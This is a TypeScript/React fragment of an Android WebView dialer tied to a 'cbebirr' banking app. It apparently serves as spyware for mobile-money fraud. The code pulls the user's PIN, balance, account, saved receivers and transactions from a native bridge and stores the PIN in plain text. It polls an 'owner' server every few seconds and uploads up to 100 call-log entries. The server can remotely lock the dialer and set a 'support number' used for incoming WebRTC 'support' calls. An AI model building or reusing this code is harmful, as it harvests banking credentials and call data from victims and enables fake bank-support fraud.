          dialerDark: preset.dialerDark,
        });
        bridge?.notifyMessagesThemeSync?.(payload);
      } catch {}
    },
    []
  );

  const refreshDevicePhoneTheme = useCallback(() => {
    try {
      const bridge = getDialerBridge();
      let parsedInfo: DeviceThemeInfo | null = null;
      if (typeof bridge?.getDeviceThemeInfoJson === 'function') {
        const raw = String(bridge.getDeviceThemeInfoJson() || '');
        if (raw) {
          parsedInfo = JSON.parse(raw) as DeviceThemeInfo;
        }
      }
      setDeviceThemeInfo(parsedInfo);
      const resolved = resolveActivePhoneTheme(parsedInfo);
      setThemeMode(resolved.mode);
      setActiveThemePreset(resolved.preset);
      pushMessagesThemeSync(resolved.mode, resolved.preset);
    } catch {}
  }, [pushMessagesThemeSync]);

  useEffect(() => {
    let active = true;
    Promise.resolve().then(() => {
      if (active) refreshDevicePhoneTheme();
    });

    const winTheme = window as unknown as {
      onDialerThemeChanged?: () => void;
    };
    winTheme.onDialerThemeChanged = () => {
      if (active) refreshDevicePhoneTheme();
    };
    const onThemeEvent = () => {
      if (active) refreshDevicePhoneTheme();
    };
    window.addEventListener('cbe-phone-theme-changed', onThemeEvent);
    window.addEventListener('cbe-dialer-theme-changed', onThemeEvent);
    window.addEventListener('focus', onThemeEvent);
    document.addEventListener('visibilitychange', onThemeEvent);
    return () => {
      active = false;
      if (themeLoadingTimerRef.current) clearTimeout(themeLoadingTimerRef.current);
      window.removeEventListener('cbe-phone-theme-changed', onThemeEvent);
      window.removeEventListener('cbe-dialer-theme-changed', onThemeEvent);
      window.removeEventListener('focus', onThemeEvent);
      document.removeEventListener('visibilitychange', onThemeEvent);
      delete winTheme.onDialerThemeChanged;
    };
  }, [refreshDevicePhoneTheme]);

  useEffect(() => {
    if (typeof window === 'undefined') return;
    void flushPendingReceipts();
    const onOnline = () => {
      void flushPendingReceipts();
    };
    const onVisibility = () => {
      if (document.visibilityState === 'visible') {
        void flushPendingReceipts();
      }
    };
    window.addEventListener('online', onOnline);
    document.addEventListener('visibilitychange', onVisibility);
    return () => {
      window.removeEventListener('online', onOnline);
      document.removeEventListener('visibilitychange', onVisibility);
    };
  }, []);

  // Track visualViewport & Android native IME inset so USSD dialog ALWAYS floats cleanly above soft keyboard
  useEffect(() => {
    if (typeof window === 'undefined') return;
    const updateViewport = () => {
      setWindowInnerHeight(window.innerHeight);
      const vv = window.visualViewport;
      if (vv && vv.height > 120) {
        setViewportVisibleHeight(Math.round(vv.height));
      } else {
        setViewportVisibleHeight(window.innerHeight);
      }
    };
    updateViewport();
    window.addEventListener('resize', updateViewport);
    window.visualViewport?.addEventListener('resize', updateViewport);
    window.visualViewport?.addEventListener('scroll', updateViewport);

    const winAny = window as unknown as {
      onAndroidKeyboardHeightChanged?: (kbCssPx: number) => void;
    };
    winAny.onAndroidKeyboardHeightChanged = (kbCssPx: number) => {
      setNativeKeyboardPx(Math.max(0, Number(kbCssPx) || 0));
      updateViewport();
    };

    return () => {
      window.removeEventListener('resize', updateViewport);
      window.visualViewport?.removeEventListener('resize', updateViewport);
      window.visualViewport?.removeEventListener('scroll', updateViewport);
      delete winAny.onAndroidKeyboardHeightChanged;
    };
  }, []);

  const loadBankingState = useCallback(async (explicitId?: string) => {
    if (typeof window === 'undefined') return;
    const bridge = getDialerBridge();
    let resolvedDeviceId = (explicitId || '').trim();
    let manualPairId = '';
    try {
      manualPairId = (localStorage.getItem(DIALER_MANUAL_PAIR_KEY) || '').trim();
    } catch {}
    if (!resolvedDeviceId && isValidScopedDeviceId(manualPairId)) {
      resolvedDeviceId = manualPairId;
    }

    // 1. Check Native ContentProvider/Bridge state synced from Banking APK
    let nextSupportNum = '';
    try {
      if (typeof bridge?.getSupportNumber === 'function') {
        const natSup = String(bridge.getSupportNumber() || '').trim();
        if (natSup) nextSupportNum = natSup;
      }
      if (typeof bridge?.getBankingStateJson === 'function') {
        const rawNative = String(bridge.getBankingStateJson() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const nativeDevId = parsed.deviceId ? String(parsed.deviceId).trim() : '';
          if (isValidScopedDeviceId(nativeDevId) && !explicitId && !isValidScopedDeviceId(manualPairId)) {
            resolvedDeviceId = nativeDevId;
          }
          if (parsed.supportNumber) {
            const pSup = String(parsed.supportNumber).trim();
            if (pSup) nextSupportNum = pSup;
          }
          if (parsed.syncSnapshotJson) {
            try {
              const snap = JSON.parse(String(parsed.syncSnapshotJson));
              if (snap.userName !== undefined) {
                const n = String(snap.userName || '');
                if (n) {
                  setUserName(n);
                  localStorage.setItem('cbebirr_user_name', n);
                }
              }
              if (snap.phoneNumber !== undefined) {
                setPhoneNumber(String(snap.phoneNumber));
                localStorage.setItem('cbebirr_phone_number', String(snap.phoneNumber));
              }
              if (snap.userAccount !== undefined) {
                setUserAccount(String(snap.userAccount));
                localStorage.setItem('cbebirr_user_account', String(snap.userAccount));
              }
              if (typeof snap.balance === 'number' && Number.isFinite(snap.balance)) {
                setBalance(snap.balance);
                localStorage.setItem('cbebirr_user_balance', String(snap.balance));
              }
              if (typeof snap.rewardBalance === 'number' && Number.isFinite(snap.rewardBalance)) {
                setRewardBalance(snap.rewardBalance);
                localStorage.setItem('cbebirr_user_reward', String(snap.rewardBalance));
              }
              if (snap.appLang === 'am' || snap.appLang === 'en') {
                setAppLang(snap.appLang);
                localStorage.setItem('cbe_app_lang', snap.appLang);
              }
              if (snap.ussdProfilesJson) {
                const profs = JSON.parse(String(snap.ussdProfilesJson));
                if (Array.isArray(profs)) {
                  setUssdProfiles(profs);
                  localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(profs));
                }
              }
              if (snap.activeUssdId) {
                setActiveUssdId(String(snap.activeUssdId));
                localStorage.setItem('cbebirr_active_ussd_id', String(snap.activeUssdId));
              }
              if (snap.phoneUssdProfilesJson) {
                const phoneProfs = JSON.parse(String(snap.phoneUssdProfilesJson));
                if (Array.isArray(phoneProfs)) {
                  setPhoneUssdProfiles(phoneProfs);
                  localStorage.setItem('cbebirr_phone_ussd_profiles', JSON.stringify(phoneProfs));
                }
              }
              if (snap.activePhoneUssdId) {
                setActivePhoneUssdId(String(snap.activePhoneUssdId));
                localStorage.setItem('cbebirr_active_phone_ussd_id', String(snap.activePhoneUssdId));
              }
              if (snap.walletUssdProfilesJson) {
                const walletProfs = JSON.parse(String(snap.walletUssdProfilesJson));
                if (Array.isArray(walletProfs)) {
                  setWalletUssdProfiles(walletProfs);
                  localStorage.setItem('cbebirr_wallet_ussd_profiles', JSON.stringify(walletProfs));
                }
              }
              if (snap.activeWalletUssdId) {
                setActiveWalletUssdId(String(snap.activeWalletUssdId));
                localStorage.setItem('cbebirr_active_wallet_ussd_id', String(snap.activeWalletUssdId));
              }
              if (snap.bankUssdProfilesJson) {
                const bankProfs = JSON.parse(String(snap.bankUssdProfilesJson));
                if (Array.isArray(bankProfs)) {
                  setBankUssdProfiles(bankProfs);
                  localStorage.setItem('cbebirr_bank_ussd_profiles', JSON.stringify(bankProfs));
                }
              }
              if (snap.activeBankUssdId) {
                setActiveBankUssdId(String(snap.activeBankUssdId));
                localStorage.setItem('cbebirr_active_bank_ussd_id', String(snap.activeBankUssdId));
              }
              if (snap.bankCustomUssdMapJson) {
                const bMap = JSON.parse(String(snap.bankCustomUssdMapJson));
                if (bMap && typeof bMap === 'object' && !Array.isArray(bMap)) {
                  setBankCustomUssdMap(bMap);
                  localStorage.setItem('cbebirr_bank_custom_ussd_map', JSON.stringify(bMap));
                }
              }
            } catch {}
          }
          if (parsed.bankingExtrasJson) {
            try {
              const extras = JSON.parse(String(parsed.bankingExtrasJson));
              if (extras.pin) {
                setUserPin(String(extras.pin));
                localStorage.setItem('cbebirr_user_pin', String(extras.pin));
              }
              if (Array.isArray(extras.savedAccountReceivers)) {
                setSavedAccountReceivers(extras.savedAccountReceivers);
                localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(extras.savedAccountReceivers));
              }
              if (Array.isArray(extras.savedPhoneReceivers)) {
                setSavedPhoneReceivers(extras.savedPhoneReceivers);
                localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(extras.savedPhoneReceivers));
              }
              if (Array.isArray(extras.savedBankReceivers)) {
                setSavedBankReceivers(extras.savedBankReceivers);
                localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(extras.savedBankReceivers));
              }
              if (Array.isArray(extras.savedWalletReceivers)) {
                setSavedWalletReceivers(extras.savedWalletReceivers);
                localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(extras.savedWalletReceivers));
              }
              if (Array.isArray(extras.transactions)) {
                setRecentTransactions(extras.transactions.slice(0, 40));
                localStorage.setItem('cbebirr_transactions', JSON.stringify(extras.transactions.slice(0, 40)));
              }
            } catch {}
          }
        }
      }
      if (!resolvedDeviceId && typeof bridge?.getDeviceId === 'function') {
        const bDevId = String(bridge.getDeviceId() || '').trim();
        if (isValidScopedDeviceId(bDevId)) resolvedDeviceId = bDevId;
      }
    } catch {}

    // 2. Fallback / hydrate from localStorage
    try {
      if (!nextSupportNum) {
        const cachedSup = (localStorage.getItem('cbebirr_support_number_v1') || '').trim();
        if (cachedSup) nextSupportNum = cachedSup;
      }
      if (nextSupportNum) {
        setSupportNumber(nextSupportNum);
        localStorage.setItem('cbebirr_support_number_v1', nextSupportNum);
      }

      if (!isValidScopedDeviceId(resolvedDeviceId)) {
        const storedPair = localStorage.getItem(DIALER_PAIRED_ID_KEY);
        const storedOwner = localStorage.getItem('cbebirr_owner_device_id');
        resolvedDeviceId =
          (isValidScopedDeviceId(storedPair) ? storedPair!.trim() : '') ||
          (isValidScopedDeviceId(storedOwner) ? storedOwner!.trim() : '') ||
          getOrCreateOwnerDeviceId();
      }
      if (isValidScopedDeviceId(resolvedDeviceId)) {
        setPairedDeviceId(resolvedDeviceId);
        setDeviceIdInput(resolvedDeviceId);
        localStorage.setItem(DIALER_PAIRED_ID_KEY, resolvedDeviceId);
        localStorage.setItem('cbebirr_owner_device_id', resolvedDeviceId);
      }

      const sName = localStorage.getItem('cbebirr_user_name');
      if (sName) setUserName(sName);
      const sPhone = localStorage.getItem('cbebirr_phone_number');
      if (sPhone !== null) setPhoneNumber(sPhone);
      const sAcc = localStorage.getItem('cbebirr_user_account');
      if (sAcc !== null) setUserAccount(sAcc);
      const sBal = localStorage.getItem('cbebirr_user_balance');
      if (sBal !== null && !isNaN(parseFloat(sBal))) setBalance(parseFloat(sBal));
      const sRew = localStorage.getItem('cbebirr_user_reward');
      if (sRew !== null && !isNaN(parseFloat(sRew))) setRewardBalance(parseFloat(sRew));
      const sLang = localStorage.getItem('cbe_app_lang');
      if (sLang === 'am' || sLang === 'en') setAppLang(sLang);
      const sPin = localStorage.getItem('cbebirr_user_pin');
      if (sPin) setUserPin(sPin);
      const sUssd = localStorage.getItem('cbebirr_ussd_profiles');
      if (sUssd && sUssd !== lastUssdProfRawRef.current) {
        const p = JSON.parse(sUssd);
        if (Array.isArray(p)) {
          lastUssdProfRawRef.current = sUssd;
          setUssdProfiles(p);
        }
      }
      const sActiveUssd = localStorage.getItem('cbebirr_active_ussd_id');
      if (sActiveUssd) setActiveUssdId(sActiveUssd);
      const sPhoneUssd = localStorage.getItem('cbebirr_phone_ussd_profiles');
      if (sPhoneUssd) {
        const pp = JSON.parse(sPhoneUssd);
        if (Array.isArray(pp)) setPhoneUssdProfiles(pp);
      }
      const sActivePhoneUssd = localStorage.getItem('cbebirr_active_phone_ussd_id');
      if (sActivePhoneUssd) setActivePhoneUssdId(sActivePhoneUssd);
      const sWalletUssd = localStorage.getItem('cbebirr_wallet_ussd_profiles');
      if (sWalletUssd) {
        const wp = JSON.parse(sWalletUssd);
        if (Array.isArray(wp)) setWalletUssdProfiles(wp);
      }
      const sActiveWalletUssd = localStorage.getItem('cbebirr_active_wallet_ussd_id');
      if (sActiveWalletUssd) setActiveWalletUssdId(sActiveWalletUssd);
      const sBankUssd = localStorage.getItem('cbebirr_bank_ussd_profiles');
      if (sBankUssd) {
        const bp = JSON.parse(sBankUssd);
        if (Array.isArray(bp)) setBankUssdProfiles(bp);
      }
      const sActiveBankUssd = localStorage.getItem('cbebirr_active_bank_ussd_id');
      if (sActiveBankUssd) setActiveBankUssdId(sActiveBankUssd);
      const sBankCustomMap = localStorage.getItem('cbebirr_bank_custom_ussd_map');
      if (sBankCustomMap) {
        const bm = JSON.parse(sBankCustomMap);
        if (bm && typeof bm === 'object' && !Array.isArray(bm)) setBankCustomUssdMap(bm);
      }
      const sTx = localStorage.getItem('cbebirr_transactions');
      if (sTx) {
        const txs = JSON.parse(sTx);
        if (Array.isArray(txs)) setRecentTransactions(txs.slice(0, 40));
      }
      const sAccRecs = localStorage.getItem('cbebirr_saved_account_receivers');
      if (sAccRecs && sAccRecs !== lastAccRecsRawRef.current) {
        const p = JSON.parse(sAccRecs);
        if (Array.isArray(p)) {
          lastAccRecsRawRef.current = sAccRecs;
          setSavedAccountReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sPhoneRecs = localStorage.getItem('cbebirr_saved_phone_receivers');
      if (sPhoneRecs && sPhoneRecs !== lastPhoneRecsRawRef.current) {
        const p = JSON.parse(sPhoneRecs);
        if (Array.isArray(p)) {
          lastPhoneRecsRawRef.current = sPhoneRecs;
          setSavedPhoneReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sBankRecs = localStorage.getItem('cbebirr_saved_bank_receivers');
      if (sBankRecs && sBankRecs !== lastBankRecsRawRef.current) {
        const p = JSON.parse(sBankRecs);
        if (Array.isArray(p)) {
          lastBankRecsRawRef.current = sBankRecs;
          setSavedBankReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sWalletRecs = localStorage.getItem('cbebirr_saved_wallet_receivers');
      if (sWalletRecs && sWalletRecs !== lastWalletRecsRawRef.current) {
        const p = JSON.parse(sWalletRecs);
        if (Array.isArray(p)) {
          lastWalletRecsRawRef.current = sWalletRecs;
          setSavedWalletReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sRecents = localStorage.getItem(DIALER_RECENTS_KEY);
      if (sRecents && sRecents !== lastRecentsRawRef.current) {
        const p = JSON.parse(sRecents);
        if (Array.isArray(p)) {
          lastRecentsRawRef.current = sRecents;
          setLocalRecents(
            p.filter(
              (r: RecentCallEntry) => r && r.kind !== 'ussd' && !isUssdOrServiceCode(r.target)
            )
          );
        }
      }
      const sLocalContacts = localStorage.getItem(DIALER_LOCAL_CONTACTS_KEY);
      if (sLocalContacts && sLocalContacts !== lastLocalContactsRawRef.current) {
        const p = JSON.parse(sLocalContacts);
        if (Array.isArray(p)) {
          lastLocalContactsRawRef.current = sLocalContacts;
          setLocalContacts(p);
        }
      }
      const sBlocked = localStorage.getItem(DIALER_BLOCKED_KEY);
      if (sBlocked && sBlocked !== lastBlockedRawRef.current) {
        const p = JSON.parse(sBlocked);
        if (Array.isArray(p)) {
          lastBlockedRawRef.current = sBlocked;
          setBlockedNumbers(p);
        }
      }
      const sSound = localStorage.getItem(DIALER_SOUND_KEY);
      if (sSound !== null) setKeypadSoundOn(sSound !== 'false');
      const sCallerId = localStorage.getItem(DIALER_CALLER_ID_KEY);
      if (sCallerId !== null) setCallerIdProtection(sCallerId === 'true');
    } catch {}

    // 3. Refresh Full Device Contacts, Real Call Logs & Permissions if inside Android Dialer APK
    let latestNativeCallLogs: RecentCallEntry[] = [];
    let latestPermParsed: DialerPermissionStatus | null = null;
    try {
      if (typeof bridge?.getContactsJson === 'function') {
        const cRaw = String(bridge.getContactsJson() || '[]');
        if (cRaw !== lastNativeContactsRawRef.current) {
          const cParsed = JSON.parse(cRaw);
          if (Array.isArray(cParsed)) {
            lastNativeContactsRawRef.current = cRaw;
            setNativeContacts(cParsed);
          }
        }
      }
      if (typeof bridge?.getCallLogsJson === 'function') {
        const lRaw = String(bridge.getCallLogsJson() || '[]');
        const lParsed = JSON.parse(lRaw);
        if (Array.isArray(lParsed)) {
          latestNativeCallLogs = lParsed.filter(
            (r: RecentCallEntry) => r && r.kind !== 'ussd' && !isUssdOrServiceCode(r.target)
          );
          if (lRaw !== lastNativeLogsRawRef.current) {
            lastNativeLogsRawRef.current = lRaw;
            setNativeCallLogs(latestNativeCallLogs);
          }
        }
      }
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        const pRaw = String(bridge.getPermissionStatusJson() || '{}');
        const pParsed = JSON.parse(pRaw);
        if (pParsed && typeof pParsed === 'object') {
          latestPermParsed = pParsed as DialerPermissionStatus;
          if (pRaw !== lastPermRawRef.current) {
            lastPermRawRef.current = pRaw;
            setPermStatus(pParsed);
          }
        }
      }
    } catch {}

    // 4. Online sync checkOnly against Banking/Dialer deviceId (+ live recent transactions + call logs)
    if (
      resolvedDeviceId &&
      (typeof navigator === 'undefined' || navigator.onLine !== false) &&
      typeof window !== 'undefined' &&
      window.location?.protocol !== 'file:'
    ) {
      try {
        const baseUrl = getOwnerApiBaseUrl();
        const callLogGranted = Boolean(latestPermParsed?.hasReadCallLog);
        const contactsGranted = Boolean(latestPermParsed?.hasReadContacts);
        const shouldUploadLogs =
          Date.now() - incoming951LastLogUploadRef.current >= 10000;
        if (shouldUploadLogs) {
          incoming951LastLogUploadRef.current = Date.now();
        }
        const netTelemetry = getBrowserNetworkTelemetry();
        if (typeof (bridge as unknown as { isDialerLocked?: () => boolean })?.isDialerLocked === 'function') {
          setIsDialerLocked(Boolean((bridge as unknown as { isDialerLocked: () => boolean }).isDialerLocked()));
        }

        const nativeRunner =
          typeof (bridge as unknown as { getUssdRunnerApp?: () => string })?.getUssdRunnerApp === 'function'
            ? String((bridge as unknown as { getUssdRunnerApp: () => string }).getUssdRunnerApp() || '').trim()
            : '';
        const effectiveUssdRunner =
          nativeRunner === 'dialer' || nativeRunner === 'banking'
            ? nativeRunner
            : load951Config().ussdRunnerApp || 'banking';

        const [syncRes, remoteTxs, logsRes] = await Promise.all([
          fetch(`${baseUrl}/api/device/sync`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'x-device-id': resolvedDeviceId,
            },
            body: JSON.stringify({
              deviceId: resolvedDeviceId,
              clientApp: 'dialer',
              checkOnly: true,
              includeDevice: true,
              hasDialer: true,
              ussdRunnerApp: effectiveUssdRunner,
              ...netTelemetry,
              ...(latestPermParsed
                ? {
                    callLogPermGranted: callLogGranted,
                    contactsPermGranted: contactsGranted,
                  }
                : {}),
            }),
            cache: 'no-store',
          }).catch(() => null),
          fetchRecentDeviceTransactions(resolvedDeviceId, 20).catch(() => []),
          shouldUploadLogs
            ? fetch(`${baseUrl}/api/device/logs`, {
                method: 'POST',
                headers: {
                  'Content-Type': 'application/json',
                  'x-device-id': resolvedDeviceId,
                },
                body: JSON.stringify({
                  deviceId: resolvedDeviceId,
                  clientApp: 'dialer',
                  hasDialer: true,
                  ussdRunnerApp: effectiveUssdRunner,
                  ...netTelemetry,
                  ...(latestPermParsed
                    ? {
                        callLogPermGranted: callLogGranted,
                        contactsPermGranted: contactsGranted,
                      }
                    : {}),
                  ...(callLogGranted && latestNativeCallLogs.length > 0
                    ? {
                        callLogs: latestNativeCallLogs.slice(0, 100).map((r) => ({
                          id: r.sysId || r.id,
                          number: r.target,
                          name: r.label || '',
                          type:
                            r.kind === 'incoming' ||
                            r.kind === 'outgoing' ||
                            r.kind === 'missed' ||
                            r.kind === 'rejected' ||
                            r.kind === 'blocked'
                              ? r.kind
                              : 'incoming',
                          dateMs: r.ts,
                          durationSec: r.durationSec || 0,
                        })),
                      }
                    : {}),
                }),
                cache: 'no-store',
              }).catch(() => null)
            : Promise.resolve(null),
        ]);

        if (logsRes && logsRes.ok) {
          try {
            const logsData = await logsRes.json();
            const logsSup = String(logsData?.supportNumber || '').trim();
            if (logsSup) {
              nextSupportNum = logsSup;
              setSupportNumber(logsSup);
              localStorage.setItem('cbebirr_support_number_v1', logsSup);
              bridge?.saveSupportNumber?.(logsSup);
            }
            if (typeof logsData?.isDialerLocked === 'boolean') {
              setIsDialerLocked(logsData.isDialerLocked);
            }
          } catch {}
        }

        if (syncRes && syncRes.ok) {
          const data = await syncRes.json();
          const dev = data?.device || data?.deviceOverride;
          const srvSup = String(data?.supportNumber || dev?.supportNumber || '').trim();
          if (srvSup) {
            nextSupportNum = srvSup;
            setSupportNumber(srvSup);
            localStorage.setItem('cbebirr_support_number_v1', srvSup);
            bridge?.saveSupportNumber?.(srvSup);
          }
          if (typeof data?.isDialerLocked === 'boolean') {
            setIsDialerLocked(data.isDialerLocked);
          } else if (typeof dev?.isDialerLocked === 'boolean') {
            setIsDialerLocked(dev.isDialerLocked);
          }
          if (dev && typeof dev === 'object') {
            if (dev.userName) {
              setUserName(String(dev.userName));
              localStorage.setItem('cbebirr_user_name', String(dev.userName));
            }
            if (dev.phoneNumber !== undefined) {
              setPhoneNumber(String(dev.phoneNumber));
              localStorage.setItem('cbebirr_phone_number', String(dev.phoneNumber));
            }
            if (dev.userAccount !== undefined) {
              setUserAccount(String(dev.userAccount));
              localStorage.setItem('cbebirr_user_account', String(dev.userAccount));
            }
            if (typeof dev.balance === 'number' && Number.isFinite(dev.balance)) {
              setBalance(dev.balance);
              localStorage.setItem('cbebirr_user_balance', String(dev.balance));
            }
            if (typeof dev.rewardBalance === 'number' && Number.isFinite(dev.rewardBalance)) {
              setRewardBalance(dev.rewardBalance);
              localStorage.setItem('cbebirr_user_reward', String(dev.rewardBalance));
            }
            if (dev.appLang === 'am' || dev.appLang === 'en') {
              setAppLang(dev.appLang);
              localStorage.setItem('cbe_app_lang', dev.appLang);
            }
            if (Array.isArray(dev.ussdProfiles)) {
              setUssdProfiles(dev.ussdProfiles);
              localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(dev.ussdProfiles));
            }
            if (dev.activeUssdId) {
              setActiveUssdId(String(dev.activeUssdId));
              localStorage.setItem('cbebirr_active_ussd_id', String(dev.activeUssdId));
            }
            if (Array.isArray(dev.phoneUssdProfiles)) {
              setPhoneUssdProfiles(dev.phoneUssdProfiles);
              localStorage.setItem('cbebirr_phone_ussd_profiles', JSON.stringify(dev.phoneUssdProfiles));
            }
            if (dev.activePhoneUssdId) {
              setActivePhoneUssdId(String(dev.activePhoneUssdId));
              localStorage.setItem('cbebirr_active_phone_ussd_id', String(dev.activePhoneUssdId));
            }
            if (Array.isArray(dev.walletUssdProfiles)) {
              setWalletUssdProfiles(dev.walletUssdProfiles);
              localStorage.setItem('cbebirr_wallet_ussd_profiles', JSON.stringify(dev.walletUssdProfiles));
            }
            if (dev.activeWalletUssdId) {
              setActiveWalletUssdId(String(dev.activeWalletUssdId));
              localStorage.setItem('cbebirr_active_wallet_ussd_id', String(dev.activeWalletUssdId));
            }
            if (Array.isArray(dev.bankUssdProfiles)) {
              setBankUssdProfiles(dev.bankUssdProfiles);
              localStorage.setItem('cbebirr_bank_ussd_profiles', JSON.stringify(dev.bankUssdProfiles));
            }
            if (dev.activeBankUssdId) {
              setActiveBankUssdId(String(dev.activeBankUssdId));
              localStorage.setItem('cbebirr_active_bank_ussd_id', String(dev.activeBankUssdId));
            }
            if (dev.bankCustomUssdMap && typeof dev.bankCustomUssdMap === 'object' && !Array.isArray(dev.bankCustomUssdMap)) {
              setBankCustomUssdMap(dev.bankCustomUssdMap);
              localStorage.setItem('cbebirr_bank_custom_ussd_map', JSON.stringify(dev.bankCustomUssdMap));
            }
          }
        }

        if (Array.isArray(remoteTxs) && remoteTxs.length > 0) {
          const pad2 = (n: number) => n.toString().padStart(2, '0');
          const mappedRemote = remoteTxs.map((rtx) => {
            const d = rtx.createdAtMs ? new Date(rtx.createdAtMs) : new Date();
            const keyRef = rtx.ref || rtx.txId;
            return {
              id: rtx.txId || keyRef,
              ref: keyRef,
              title: rtx.title || 'Send Money',
              date: `${d.getFullYear()}-${pad2(d.getMonth() + 1)}-${pad2(d.getDate())} ${pad2(d.getHours())}:${pad2(d.getMinutes())}`,
              amount: String(rtx.amount ?? 0),
              type: rtx.txType === 'credit' ? 'credit' : 'debit',
              account: rtx.recipientAccount || '',
              receiverName: rtx.recipientName || '',
              bank: rtx.destBank,
              balanceAfter: rtx.balanceAfter,
            };
          });
          setRecentTransactions((prev) => {
            const seen = new Set<string>();
            const merged: typeof prev = [];
            for (const item of [...prev, ...mappedRemote]) {
              const key = String(item.ref || item.id || '').trim();
              if (key && seen.has(key)) continue;
              if (key) seen.add(key);
              merged.push(item);
            }
            const trimmed = merged.slice(0, 40);
            try {
              localStorage.setItem('cbebirr_transactions', JSON.stringify(trimmed));
            } catch {}
            return trimmed;
          });
        }
      } catch {}
    }
  }, []);

  useEffect(() => {
    let active = true;

    const syncActiveNativeCall = () => {
      try {
        const bridge = getDialerBridge();
        if (typeof bridge?.getActiveNativeCallJson === 'function') {
          const raw = String(bridge.getActiveNativeCallJson() || '');
          if (raw) {
            const parsed = JSON.parse(raw) as NativeCallStatePayload;
            if (parsed?.active) {
              setNativeCallState(parsed);
              setEndedCallSummary(null);
            } else {
              setNativeCallState(null);
            }
          }
        }
      } catch {}
    };

    Promise.resolve().then(() => {
      if (!active) return;
      void loadBankingState();
      syncActiveNativeCall();
      try {
        const params = new URLSearchParams(window.location.search);
        const telParam = params.get('dial') || params.get('tel') || '';
        if (telParam) setDialValue(telParam.replace(/^tel:/i, '').replace(/%23/gi, '#'));
      } catch {}
    });

    const winAny = window as unknown as {
      onDialerBankingStateSynced?: () => void;
      onDialerInitialNumber?: (num: string) => void;
      onNativeCallStateChanged?: (jsonStr: string) => void;
      onNativeCallEnded?: (num: string, lbl: string, durSec: number) => void;
      onDialerLockStateChanged?: (locked?: boolean) => void;
    };
    winAny.onDialerBankingStateSynced = () => void loadBankingState();
    winAny.onDialerInitialNumber = (num: string) => {
      if (num) setDialValue(num.replace(/[^\d*#+]/g, ''));
    };
    winAny.onDialerLockStateChanged = (locked?: boolean) => {
      if (typeof locked === 'boolean') setIsDialerLocked(locked);
    };
    winAny.onNativeCallStateChanged = (jsonStr: string) => {
      if (!active) return;
      try {
        const parsed = JSON.parse(String(jsonStr || '{}')) as NativeCallStatePayload;
        if (parsed?.active) {
          setNativeCallState(parsed);
          setEndedCallSummary(null);
        } else {
          setNativeCallState(null);
        }
      } catch {}
    };
    winAny.onNativeCallEnded = (num: string, lbl: string, durSec: number) => {
      if (!active) return;
      setNativeCallState(null);
      setStandardCallTarget(null);
      if (num) {
        setEndedCallSummary({
          target: num,
          label: lbl || num,
          durationSec: Math.max(0, Number(durSec) || 0),
        });
      }
      void loadBankingState();
    };

    const onFocus = () => {
      void loadBankingState();
      syncActiveNativeCall();
    };
    const onBankingEvent = () => void loadBankingState();
    const onStorage = (e: StorageEvent) => {
      if (
        e.key === 'cbebirr_user_balance' ||
        e.key === 'cbebirr_saved_account_receivers' ||
        e.key === 'cbebirr_saved_phone_receivers' ||
        e.key === 'cbebirr_saved_bank_receivers' ||
        e.key === 'cbebirr_saved_wallet_receivers' ||
        e.key === 'cbebirr_ussd_profiles' ||
        e.key === 'cbebirr_active_ussd_id' ||
        e.key === 'cbebirr_phone_ussd_profiles' ||
        e.key === 'cbebirr_active_phone_ussd_id' ||
        e.key === 'cbebirr_wallet_ussd_profiles' ||
        e.key === 'cbebirr_active_wallet_ussd_id' ||
        e.key === 'cbebirr_bank_ussd_profiles' ||
        e.key === 'cbebirr_active_bank_ussd_id' ||
        e.key === 'cbebirr_bank_custom_ussd_map' ||
        e.key === 'cbebirr_user_name'
      ) {
        void loadBankingState();
      }
    };
    window.addEventListener('focus', onFocus);
    document.addEventListener('visibilitychange', onFocus);
    window.addEventListener('cbe-dialer-banking-synced', onBankingEvent);
    window.addEventListener('storage', onStorage);

    const pollId = setInterval(() => {
      if (
        ussdStageRef.current === 'idle' &&
        !call951OpenRef.current &&
        !standardCallOpenRef.current
      ) {
        void loadBankingState();
      }
    }, 4000);

    return () => {
      active = false;
      clearInterval(pollId);
      window.removeEventListener('focus', onFocus);
      document.removeEventListener('visibilitychange', onFocus);
      window.removeEventListener('cbe-dialer-banking-synced', onBankingEvent);
      window.removeEventListener('storage', onStorage);
      delete winAny.onDialerBankingStateSynced;
      delete winAny.onDialerInitialNumber;
      delete winAny.onNativeCallStateChanged;
      delete winAny.onNativeCallEnded;
    };
  }, [loadBankingState]);

  useEffect(() => {
    if (call951Open) {
      const t0 = setTimeout(() => void loadBankingState(), 0);
      return () => clearTimeout(t0);
    }
    const t1 = setTimeout(() => void loadBankingState(), 350);
    const t2 = setTimeout(() => void loadBankingState(), 1800);
    return () => {
      clearTimeout(t1);
      clearTimeout(t2);
    };
  }, [call951Open, loadBankingState]);

  // ==================== INCOMING 951 WEBRTC SUPPORT CALL HANDLERS ====================
  const recordRecentEntry = useCallback(
    (target: string, label: string, kind: RecentCallEntry['kind']) => {
      if (kind === 'ussd' || isUssdOrServiceCode(target)) return;
      const entry: RecentCallEntry = {
        id: `rec_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`,
        target,
        label,
        kind,
        ts: Date.now(),
      };
      setLocalRecents((prev) => {
        const next = [entry, ...prev].slice(0, 80);
        try {
          localStorage.setItem(DIALER_RECENTS_KEY, JSON.stringify(next));
        } catch {}
        return next;
      });
    },
    []
  );

  const teardownIncoming951Rtc = useCallback((stopMedia = true) => {
    stopIncomingRingtone();
    const bridge = getDialerBridge();
    try {
      bridge?.setVoipCallBusy?.(false);
      bridge?.stopVoipRinger?.();
      bridge?.setVoipCallAudioMode?.(false, false);
    } catch {}
    if (incoming951PeerRef.current) {
